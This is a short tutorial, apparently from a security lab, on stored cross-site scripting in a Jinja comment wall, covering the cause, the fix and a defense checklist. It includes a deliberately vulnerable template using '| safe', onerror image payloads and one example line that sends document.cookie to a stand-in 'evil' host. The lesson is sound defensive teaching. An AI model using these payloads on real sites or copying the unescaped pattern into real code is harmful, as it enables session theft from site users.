# Stored XSS — Lesson

Cross-Site Scripting (XSS) is when an attacker gets the browser to execute JavaScript inside the victim's session, in the trusted origin of your site. **Stored** XSS means the payload is saved on the server (here: in the comments table) and re-served to every later visitor.

## The vulnerable code

The comment body is rendered with `| safe`, which tells Jinja "this is already trusted HTML, don't escape it":

```jinja
<li><b>{{ c.author }}</b> — {{ c.body | safe }}</li>
```

If the body is `<img src=x onerror="alert(1)">`, the page emits exactly that markup. The browser tries to load `x`, fails, and runs `alert(1)`.

## The exploit

Post a comment with body:

```html
<img src=x onerror="alert('xss by '+document.domain)">
```

Now every user who loads the comment wall runs that JS. With a real payload an attacker could:

- exfiltrate cookies (`fetch('https://evil/c?d='+document.cookie)`),
- read DOM/localStorage,
- make authenticated requests as the victim,
- rewrite the page (phishing).

## Why `| safe` exists at all

Sometimes you genuinely want to render trusted HTML (e.g. a Markdown-rendered article from a trusted author). The rule: `| safe` is for content **you produced**, not content the **user** supplied.

## The fix — escape on output

Just remove `| safe`. Jinja's default auto-escaping turns:

```
<img src=x onerror=alert(1)>
```

into:

```
&lt;img src=x onerror=alert(1)&gt;
```

— which the browser displays as text, not as HTML.

## Defense checklist

- Escape on **output**, by context (HTML body, attribute, JS string, URL — they're different).
- Set a strict **Content Security Policy** so even if XSS slips in, inline scripts and remote scripts can't run.
- Mark session cookies `HttpOnly` so JS can't read them, and `Secure` + `SameSite=Lax/Strict`.
- For rich-text input, run it through a vetted sanitizer like DOMPurify or Bleach with an allowlist of tags/attrs. Don't write your own.
- Sanitizing on **input** is fine as defense-in-depth, but escape on output is the real fix — the same data may be rendered into multiple contexts.
